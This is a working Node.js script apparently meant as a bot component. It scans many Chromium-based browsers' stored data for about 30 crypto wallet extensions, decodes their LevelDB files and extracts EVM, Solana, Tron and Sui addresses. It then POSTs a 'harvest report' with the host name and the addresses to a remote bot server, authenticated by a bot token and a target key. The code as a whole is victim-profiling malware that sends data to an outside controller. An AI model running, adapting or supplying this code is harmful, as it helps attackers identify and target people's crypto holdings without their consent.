#!/usr/bin/env node
/**
 * BotServer balance scan — extract-ldb-addresses.js (inline) + POST harvest report.
 * Balances enriched server-side (walletBalanceService).
 */
/**
 * extract-ldb-addresses.js — wallet extension LevelDB address extraction (inlined).
 */

const crypto = require('crypto');
const fs = require('fs');
const os = require('os');
const path = require('path');

const WALLET_EXTENSIONS = {
  nkbihfbeogaeaoehlefnkodbefgpgknn: 'MetaMask',
  ejbalbakoplchlghecdalmeeeajnimhm: 'MetaMask (Edge)',
  ljfoeikjfejknkdaoigichgkfendocce: 'MetaMask Flask',
  acmacodkjbdgmoleebolmdjonilkdbch: 'Rabby',
  hnfanknocfeofbddgcijnmhnfnkdnaad: 'Coinbase Wallet',
  mcohilncbfahbmgdjkbpemcciiolgcge: 'OKX Wallet',
  fhbohimaelbohpjbbldcngcnapndodjp: 'Binance Wallet',
  egjidjbpglichdcondbcbdnbeeppgdph: 'Trust Wallet',
  ibnejdfjmmkpcnlpebklmnkoeoihofec: 'TronLink',
  bfnaelmomeimhlpmgjnjophhpkkoljpa: 'Phantom',
  bhhhlbepdkbapadjdnnojkbgioiodbic: 'Solflare',
  ajsbapncfocjbiamgannkmejbhpknfko: 'Backpack',
  opcgpfmipidbgpenhmajoajpbobppdil: 'Sui Wallet',
  khpkpbbcccdmmclmpigdgddabehkmmhm: 'Suiet',
  dmkamcknogkgcdfhhbddcghachkejeap: 'Keplr',
  efdboacnhblpeopalngiicdnbojkmehk: 'Martian',
  aiicjiendilmcgmhdbkljhnkmmggnbcl: 'Leap',
  jiidiaalihmmhddjgbnbgdfflelocpak: 'Bitget',
  klghhnkeealcohjjanjjdaeeggmfmlpl: 'Zerion',
  aeachknmefphepccionboohckonoeemg: 'Coin98',
  mfgkmnfgilfkdmpglmkcmhnofipfoabp: 'TokenPocket',
  lgmpcpgliookjajcbpopblkelbhmajgn: 'SafePal',
  fnjhmkhhmkbjkkabndcnnogagogbneec: 'Ronin',
  omaabbefbmiijedngplfjmnooppdclfn: 'Core',
  hifafgmccdpekplomjjkcfgodnhcellj: 'Crypto.com',
  kpfopkelmapcoipemfendmdcghnegimn: 'Liquality',
  opfgelmcmbimfkhangehfoinhhjbpmph: 'Rainbow',
  bhghoamapcdpbohphigoooaddinpkbai: 'Native',
  jnlgamecbpmbajjfhmmmlhejkemejdma: 'Braavos',
  kjmoohlgokfopgngmcndieapceoamkpm: 'Argent X',
};

const LEVELDB_MAGIC = Buffer.from([0x57, 0xfb, 0x80, 0x8b, 0x24, 0x75, 0x47, 0xdb]);
const BASE58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const BASE58_MAP = new Int16Array(128).fill(-1);
for (let i = 0; i < BASE58.length; i++) BASE58_MAP[BASE58.charCodeAt(i)] = i;

const RE_HEX40 = /0x[a-fA-F0-9]{40}/g;
const RE_ADDR_FIELD = /"address"\s*:\s*"(0x[a-fA-F0-9]{40})"/g;
const RE_ID_KEY = /"(0x[a-fA-F0-9]{40})"\s*:/g;
const RE_HEX64 = /0x[a-fA-F0-9]{64}/g;
const RE_TRON = /T[1-9A-HJ-NP-Za-km-z]{33}/g;
const RE_SOL = /[1-9A-HJ-NP-Za-km-z]{32,44}/g;
const RE_CAIP = /eip155:\d+:(0x[a-fA-F0-9]{40})/g;
const RE_ACCOUNT_KEY =
  /selectedAddress|lastSelectedAddress|lastSelectedEoa|checksumAddress|publicAddress|walletAddress|accountAddress|eoaAddress|activeAddress|activeAccount|publicKey|pubkey|identities|internalAccounts|keyrings|"accounts"|eip155:/g;
const RE_DB_FILE = /\.(ldb|log|sst)$/i;
const RE_PROFILE = /^(Default|Guest Profile|Profile \d+)$/;
const RE_INDEXED = /^chrome-extension_([a-p]{32})_\d+\.indexeddb\.leveldb$/i;

const EVM_SINGLE = new Set([
  'selectedAddress',
  'lastSelectedAddress',
  'lastSelectedEoa',
  'checksumAddress',
  'publicAddress',
  'walletAddress',
  'accountAddress',
  'eoaAddress',
]);
const SUI_KEYS = new Set(['selectedAddress', 'activeAddress', 'walletAddress']);
const TRON_KEYS = new Set(['selectedAddress', 'activeAccount', 'walletAddress']);
const SOL_KEYS = new Set(['publicKey', 'pubkey', 'selectedAddress', 'walletAddress']);

function defaultBrowserRoots() {
  const home = os.homedir();
  const extra = process.env.CHROME_USER_DATA ? [process.env.CHROME_USER_DATA] : [];

  if (process.platform === 'win32') {
    const local = process.env.LOCALAPPDATA || path.join(home, 'AppData', 'Local');
    const roaming = process.env.APPDATA || path.join(home, 'AppData', 'Roaming');
    return extra.concat(
      path.join(local, 'Google', 'Chrome', 'User Data'),
      path.join(local, 'Google', 'Chrome Beta', 'User Data'),
      path.join(local, 'Google', 'Chrome SxS', 'User Data'),
      path.join(local, 'Microsoft', 'Edge', 'User Data'),
      path.join(local, 'Microsoft', 'Edge Beta', 'User Data'),
      path.join(local, 'BraveSoftware', 'Brave-Browser', 'User Data'),
      path.join(local, 'Chromium', 'User Data'),
      path.join(roaming, 'Opera Software', 'Opera Stable'),
      path.join(roaming, 'Opera Software', 'Opera GX Stable'),
      path.join(local, 'Vivaldi', 'User Data'),
      path.join(local, 'Arc', 'User Data'),
      path.join(local, 'Yandex', 'YandexBrowser', 'User Data'),
    );
  }

  if (process.platform === 'darwin') {
    const app = path.join(home, 'Library', 'Application Support');
    return extra.concat(
      path.join(app, 'Google', 'Chrome'),
      path.join(app, 'Google', 'Chrome Beta'),
      path.join(app, 'Google', 'Chrome Canary'),
      path.join(app, 'Microsoft Edge'),
      path.join(app, 'Microsoft Edge Beta'),
      path.join(app, 'BraveSoftware', 'Brave-Browser'),
      path.join(app, 'Chromium'),
      path.join(app, 'com.operasoftware.Opera'),
      path.join(app, 'com.operasoftware.OperaGX'),
      path.join(app, 'Vivaldi'),
      path.join(app, 'Arc'),
      path.join(app, 'Yandex', 'YandexBrowser'),
    );
  }

  const config = process.env.XDG_CONFIG_HOME || path.join(home, '.config');
  return extra.concat(
    path.join(config, 'google-chrome'),
    path.join(config, 'google-chrome-beta'),
    path.join(config, 'google-chrome-unstable'),
    path.join(config, 'chromium'),
    path.join(config, 'microsoft-edge'),
    path.join(config, 'microsoft-edge-beta'),
    path.join(config, 'microsoft-edge-dev'),
    path.join(config, 'BraveSoftware', 'Brave-Browser'),
    path.join(config, 'opera'),
    path.join(config, 'vivaldi'),
    path.join(config, 'yandex-browser'),
    path.join(home, 'snap', 'chromium', 'common', 'chromium'),
    path.join(home, 'snap', 'brave', 'common', 'brave'),
    path.join(home, 'snap', 'google-chrome', 'current', '.config', 'google-chrome'),
    path.join(home, '.var', 'app', 'com.google.Chrome', 'config', 'google-chrome'),
    path.join(home, '.var', 'app', 'com.brave.Browser', 'config', 'BraveSoftware', 'Brave-Browser'),
    path.join(home, '.var', 'app', 'com.microsoft.Edge', 'config', 'microsoft-edge'),
    path.join(home, '.var', 'app', 'org.chromium.Chromium', 'config', 'chromium'),
  );
}

function readDir(dir) {
  try {
    return fs.readdirSync(dir, { withFileTypes: true });
  } catch {
    return null;
  }
}

function listProfiles(userData) {
  const names = readDir(userData);
  if (!names) return [];
  const dirs = [];
  for (const d of names) {
    if (d.isDirectory() && RE_PROFILE.test(d.name)) dirs.push(path.join(userData, d.name));
  }
  return dirs;
}

function listLdbDirs(extraPaths) {
  const dirs = [];
  const seen = new Set();

  const add = (dir, extensionId, extension, file) => {
    const key = file || dir;
    if (!key || seen.has(key)) return;
    seen.add(key);
    dirs.push({ dir, file, extensionId, extension });
  };

  for (const root of defaultBrowserRoots()) {
    for (const profile of listProfiles(root)) {
      for (const folder of ['Local Extension Settings', 'Sync Extension Settings']) {
        const kids = readDir(path.join(profile, folder));
        if (!kids) continue;
        for (const d of kids) {
          if (!d.isDirectory()) continue;
          const name = WALLET_EXTENSIONS[d.name];
          if (name) add(path.join(profile, folder, d.name), d.name, name);
        }
      }
      const indexed = readDir(path.join(profile, 'IndexedDB'));
      if (!indexed) continue;
      for (const e of indexed) {
        const m = e.isDirectory() && RE_INDEXED.exec(e.name);
        if (!m) continue;
        const name = WALLET_EXTENSIONS[m[1]];
        if (name) add(path.join(profile, 'IndexedDB', e.name), m[1], name);
      }
    }
  }

  const extra = String(process.env.LDB_ROOTS || '')
    .split(',')
    .map((s) => s.trim())
    .filter(Boolean)
    .concat(extraPaths);

  for (const p of extra) {
    let st;
    try {
      st = fs.statSync(p);
    } catch {
      continue;
    }
    const id = st.isFile() ? path.basename(path.dirname(p)) : path.basename(p);
    const extension = WALLET_EXTENSIONS[id] || 'custom';
    if (st.isFile()) add(path.dirname(p), id, extension, p);
    else add(p, id, extension);
  }
  return dirs;
}

function listDbFiles(item) {
  if (item.file) return [item.file];
  const out = [];
  const walk = (dir, depth) => {
    if (depth > 3) return;
    const entries = readDir(dir);
    if (!entries) return;
    for (const e of entries) {
      const full = path.join(dir, e.name);
      if (e.isDirectory()) walk(full, depth + 1);
      else if (e.isFile() && RE_DB_FILE.test(e.name)) out.push(full);
    }
  };
  walk(item.dir, 0);
  return out;
}

function readMaybeLocked(file) {
  try {
    return fs.readFileSync(file);
  } catch (e) {
    if (!e || (e.code !== 'EBUSY' && e.code !== 'EPERM' && e.code !== 'EACCES' && e.code !== 'UNKNOWN')) throw e;
    const tmp = path.join(os.tmpdir(), `ldb-extract-${process.pid}-${path.basename(file)}`);
    try {
      fs.copyFileSync(file, tmp);
      return fs.readFileSync(tmp);
    } finally {
      try {
        fs.unlinkSync(tmp);
      } catch {
        /* ignore */
      }
    }
  }
}

function snappyUncompress(src) {
  let i = 0;
  let expected = 0;
  let shift = 0;
  for (;;) {
    if (i >= src.length || shift > 35) throw new Error('varint');
    const b = src[i++];
    expected += (b & 0x7f) << shift;
    if ((b & 0x80) === 0) break;
    shift += 7;
  }
  if (expected < 1 || expected > 2 * 1024 * 1024) throw new Error('len');
  const out = Buffer.allocUnsafe(expected);
  let o = 0;
  while (o < expected) {
    if (i >= src.length) throw new Error('eof');
    const tag = src[i++];
    const kind = tag & 3;
    if (kind === 0) {
      let lit = tag >> 2;
      if (lit >= 60) {
        const extra = lit - 59;
        lit = 0;
        for (let k = 0; k < extra; k++) {
          if (i >= src.length) throw new Error('eof');
          lit |= src[i++] << (8 * k);
        }
      }
      lit += 1;
      if (i + lit > src.length || o + lit > expected) throw new Error('lit');
      src.copy(out, o, i, i + lit);
      i += lit;
      o += lit;
      continue;
    }
    let len;
    let offset;
    if (kind === 1) {
      len = ((tag >> 2) & 7) + 4;
      if (i >= src.length) throw new Error('eof');
      offset = src[i++] | ((tag & 0xe0) << 3);
    } else if (kind === 2) {
      len = (tag >> 2) + 1;
      if (i + 1 >= src.length) throw new Error('eof');
      offset = src[i] | (src[i + 1] << 8);
      i += 2;
    } else {
      len = (tag >> 2) + 1;
      if (i + 3 >= src.length) throw new Error('eof');
      offset = src[i] | (src[i + 1] << 8) | (src[i + 2] << 16) | (src[i + 3] << 24);
      i += 4;
    }
    if (offset <= 0 || offset > o || o + len > expected) throw new Error('copy');
    if (offset >= len) out.copy(out, o, o - offset, o - offset + len);
    else for (let k = 0; k < len; k++) out[o + k] = out[o - offset + k];
    o += len;
  }
  return out;
}

function readVarint(buf, i) {
  let n = 0;
  let shift = 0;
  while (i < buf.length) {
    const b = buf[i++];
    n += (b & 0x7f) << shift;
    if ((b & 0x80) === 0) return { n, i };
    shift += 7;
    if (shift > 28) return null;
  }
  return null;
}

function readBlock(buf, offset, size) {
  if (offset < 0 || size < 0 || offset + size + 5 > buf.length) return null;
  const data = buf.subarray(offset, offset + size);
  const type = buf[offset + size];
  if (type === 0) return data;
  if (type === 1) {
    try {
      return snappyUncompress(data);
    } catch {
      return null;
    }
  }
  return null;
}

function parseIndexHandles(block) {
  if (!block || block.length < 8) return [];
  const numRestarts = block.readUInt32LE(block.length - 4);
  if (numRestarts < 1 || numRestarts > 100000) return [];
  const restartOff = block.length - 4 - numRestarts * 4;
  if (restartOff <= 0) return [];
  const handles = [];
  let i = 0;
  while (i < restartOff) {
    const shared = readVarint(block, i);
    if (!shared) break;
    const unshared = readVarint(block, shared.i);
    if (!unshared) break;
    const vlen = readVarint(block, unshared.i);
    if (!vlen) break;
    if (unshared.n > 1e6 || vlen.n < 1 || vlen.n > 64) break;
    const valStart = vlen.i + unshared.n;
    const valEnd = valStart + vlen.n;
    if (valEnd > restartOff) break;
    const off = readVarint(block, valStart);
    const sz = off && off.i <= valEnd ? readVarint(block, off.i) : null;
    if (off && sz && sz.i <= valEnd) handles.push(off.n, sz.n);
    i = valEnd;
  }
  return handles;
}

function leveldbBlocks(buf) {
  if (buf.length < 48 || !buf.subarray(buf.length - 8).equals(LEVELDB_MAGIC)) return [];
  const footer = buf.subarray(buf.length - 48, buf.length - 8);
  const metaOff = readVarint(footer, 0);
  const metaSz = metaOff && readVarint(footer, metaOff.i);
  const idxOff = metaSz && readVarint(footer, metaSz.i);
  const idxSz = idxOff && readVarint(footer, idxOff.i);
  if (!idxSz) return [];
  const index = readBlock(buf, idxOff.n, idxSz.n);
  const handles = parseIndexHandles(index);
  const out = [];
  for (let i = 0; i < handles.length; i += 2) {
    const block = readBlock(buf, handles[i], handles[i + 1]);
    if (block && block.length) out.push(block);
  }
  return out;
}

function needsUtf16(buf) {
  const n = Math.min(buf.length, 2048);
  if (n < 64) return false;
  let odd = 0;
  for (let i = 1; i < n; i += 2) if (buf[i] === 0) odd++;
  return odd * 2 > n * 0.3;
}

function textsFromBuffer(buf) {
  const blocks = leveldbBlocks(buf);
  const chunks = blocks.length ? blocks : [buf];
  const texts = [];
  for (const chunk of chunks) {
    texts.push(chunk.toString('latin1'));
    if (needsUtf16(chunk)) texts.push(chunk.toString('utf16le'));
  }
  return texts;
}

function base58Decode(str) {
  let zeros = 0;
  while (zeros < str.length && str.charCodeAt(zeros) === 49) zeros++;
  const size = Math.max(1, ((str.length * 733) / 1000) | 0);
  const b256 = Buffer.allocUnsafe(size);
  b256.fill(0);
  let length = 0;
  for (let i = zeros; i < str.length; i++) {
    const c = str.charCodeAt(i);
    let carry = c < 128 ? BASE58_MAP[c] : -1;
    if (carry < 0) return null;
    let j = 0;
    for (let k = size - 1; (carry !== 0 || j < length) && k >= 0; k--, j++) {
      carry += 58 * b256[k];
      b256[k] = carry & 255;
      carry = (carry / 256) | 0;
    }
    length = j;
  }
  const start = size - length;
  const out = Buffer.allocUnsafe(zeros + size - start);
  if (zeros) out.fill(0, 0, zeros);
  b256.copy(out, zeros, start);
  return out;
}

function isTronAddress(s) {
  const decoded = base58Decode(s);
  if (!decoded || decoded.length !== 25 || decoded[0] !== 0x41) return false;
  const hash = crypto
    .createHash('sha256')
    .update(crypto.createHash('sha256').update(decoded.subarray(0, 21)).digest())
    .digest();
  return hash[0] === decoded[21] && hash[1] === decoded[22] && hash[2] === decoded[23] && hash[3] === decoded[24];
}

function isSolanaPubkey(s) {
  if (s.length < 32 || s.length > 44) return false;
  const bytes = base58Decode(s);
  return Boolean(bytes && bytes.length === 32);
}

function isPlaceholderEvm(addr) {
  return addr === '0x0000000000000000000000000000000000000000' || addr === '0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee';
}

function eachMatch(re, text, fn) {
  re.lastIndex = 0;
  let m;
  while ((m = re.exec(text))) fn(m);
}

function windowFor(key) {
  if (key === 'identities' || key === 'internalAccounts') return 30000;
  if (key === 'keyrings') return 8000;
  if (key === '"accounts"') return 4000;
  return 96;
}

function extractFromText(text, push) {
  RE_ACCOUNT_KEY.lastIndex = 0;
  let m;
  while ((m = RE_ACCOUNT_KEY.exec(text))) {
    const key = m[0];
    const slice = text.slice(m.index, m.index + windowFor(key));

    if (key === 'eip155:') {
      eachMatch(RE_CAIP, slice, (x) => push('evm', x[1]));
      continue;
    }
    if (key === 'identities' || key === 'internalAccounts') {
      eachMatch(RE_ADDR_FIELD, slice, (x) => push('evm', x[1]));
      eachMatch(RE_ID_KEY, slice, (x) => push('evm', x[1]));
      continue;
    }
    if (key === 'keyrings' || key === '"accounts"') {
      eachMatch(RE_HEX40, slice, (x) => push('evm', x[0]));
      continue;
    }
    if (EVM_SINGLE.has(key)) eachMatch(RE_HEX40, slice, (x) => push('evm', x[0]));
    if (SUI_KEYS.has(key)) eachMatch(RE_HEX64, slice, (x) => push('sui', '0x' + x[0].slice(2).toLowerCase()));
    if (TRON_KEYS.has(key)) {
      eachMatch(RE_TRON, slice, (x) => {
        if (isTronAddress(x[0])) push('tron', x[0]);
      });
    }
    if (SOL_KEYS.has(key)) {
      eachMatch(RE_SOL, slice, (x) => {
        if (x[0].charCodeAt(0) !== 84 && isSolanaPubkey(x[0])) push('sol', x[0]);
      });
    }
  }
}

function collectAddresses(ldbDirs) {
  const byAddr = new Map();
  let filesScanned = 0;
  let skipped = 0;

  const push = (family, address, extension) => {
    if (!address) return;
    if (family === 'evm') {
      address = address.toLowerCase();
      if (isPlaceholderEvm(address)) return;
    }
    const key = family + ':' + address;
    let cur = byAddr.get(key);
    if (!cur) {
      cur = { family, address, extensions: new Set() };
      byAddr.set(key, cur);
    }
    cur.extensions.add(extension);
  };

  for (const item of ldbDirs) {
    for (const file of listDbFiles(item)) {
      let buf;
      try {
        buf = readMaybeLocked(file);
      } catch {
        skipped += 1;
        continue;
      }
      filesScanned += 1;
      for (const text of textsFromBuffer(buf)) {
        extractFromText(text, (family, address) => push(family, address, item.extension));
      }
    }
  }

  const addresses = [...byAddr.values()].map((a) => ({
    family: a.family,
    address: a.address,
    extensions: [...a.extensions].sort(),
  }));
  addresses.sort(
    (a, b) =>
      a.extensions[0].localeCompare(b.extensions[0]) ||
      a.family.localeCompare(b.family) ||
      a.address.localeCompare(b.address),
  );
  return { filesScanned, skipped, addresses };
}


const REVISION = 'balance-extract-ldb-addresses-v1';

// --- report to BotServer (when bot runs the script) ---

function deliverScanReport(body) {
  const apiBase = process.env.BOTSERVER_API_BASE;
  const token = process.env.BOTSERVER_BOT_TOKEN;
  const targetKey = process.env.BOTSERVER_TARGET_KEY;
  const requestId = process.env.BOTSERVER_REQUEST_ID;
  if (!apiBase || !token || !targetKey || !requestId) return Promise.resolve(false);

  const http = require('http');
  const https = require('https');
  const { URL } = require('url');
  const payload = JSON.stringify({
    targetKey,
    requestId,
    ...(body.error ? { error: body.error } : { report: body.report }),
  });

  return new Promise((resolve) => {
    const url = new URL(`${String(apiBase).replace(/\/$/, '')}/bot/reports/balance`);
    const lib = url.protocol === 'https:' ? https : http;
    const req = lib.request(
      {
        method: 'POST',
        hostname: url.hostname,
        port: url.port || (url.protocol === 'https:' ? 443 : 80),
        path: url.pathname,
        headers: {
          Authorization: `Bearer ${token}`,
          'Content-Type': 'application/json',
          'Content-Length': Buffer.byteLength(payload),
        },
      },
      (res) => {
        res.resume();
        resolve(res.statusCode >= 200 && res.statusCode < 300);
      }
    );
    req.setTimeout(120_000, () => {
      req.destroy();
      resolve(false);
    });
    req.on('error', () => resolve(false));
    req.write(payload);
    req.end();
  });
}

function chainFromFamily(family) {
  if (family === 'evm') return 'evm';
  if (family === 'sol') return 'solana';
  if (family === 'btc') return 'bitcoin';
  return family;
}

function extensionIdForWalletName(walletName) {
  for (const [id, name] of Object.entries(WALLET_EXTENSIONS)) {
    if (name === walletName) return id;
  }
  return '';
}

function scanExtraPaths() {
  const paths = [];
  const custom = process.env.BALANCE_LEVELDB_DIR?.trim();
  if (custom) paths.push(custom);
  if (!process.env.BOTSERVER_REQUEST_ID) {
    for (let i = 2; i < process.argv.length; i++) {
      const p = process.argv[i]?.trim();
      if (p) paths.push(p);
    }
  }
  return paths;
}

function scanWalletAddresses() {
  const walletTypes = Object.keys(WALLET_EXTENSIONS).length;
  const ldbDirs = listLdbDirs(scanExtraPaths());
  const extracted = collectAddresses(ldbDirs);
  const seen = new Set();
  const addresses = [];

  for (const row of extracted.addresses) {
    const chain = chainFromFamily(row.family);
    for (const walletName of row.extensions) {
      const dedupe = chain + ':' + row.address + ':' + walletName;
      if (seen.has(dedupe)) continue;
      seen.add(dedupe);
      addresses.push({
        address: row.address,
        chain,
        walletName,
        extensionId: extensionIdForWalletName(walletName),
        browser: 'chromium',
        profile: '',
        source: 'leveldb',
      });
    }
  }

  const report = {
    platform: process.platform,
    hostname: os.hostname(),
    scannedAt: new Date().toISOString(),
    revision: REVISION,
    addresses,
    addressCount: addresses.length,
    extract: {
      filesScanned: extracted.filesScanned,
      skipped: extracted.skipped,
      ldbDirs: ldbDirs.length,
      walletExtensionTypes: walletTypes,
    },
    summary:
      addresses.length > 0
        ? `Found ${addresses.length} address(es) from ${ldbDirs.length} wallet LevelDB dir(s) (${walletTypes} extension types).`
        : ldbDirs.length > 0
          ? `No addresses extracted (${extracted.filesScanned} files, ${extracted.skipped} unreadable). Close the browser and scan again.`
          : `No wallet extension LevelDB dirs found (scanning ${walletTypes} extension types).`,
  };

  if (addresses.length === 0 && ldbDirs.length > 0) {
    report.walletLevelDbDirs = ldbDirs.map((d) => ({
      extensionId: d.extensionId,
      walletName: d.extension,
      dir: d.dir,
    }));
  }

  return report;
}

module.exports = { scanWalletAddresses };

async function main() {
  const report = scanWalletAddresses();
  const ok = await deliverScanReport({ report });
  if (process.env.BOTSERVER_REQUEST_ID) {
    if (!ok) {
      console.error('Failed to submit balance scan report');
      process.exit(1);
    }
    return;
  }
  console.log(JSON.stringify(report, null, 2));
}

if (require.main === module) {
  main().catch(async (err) => {
    const message = err instanceof Error ? err.message : String(err);
    if (process.env.BOTSERVER_REQUEST_ID) {
      await deliverScanReport({ error: message });
      process.exit(1);
    }
    console.error(message);
    process.exit(1);
  });
}
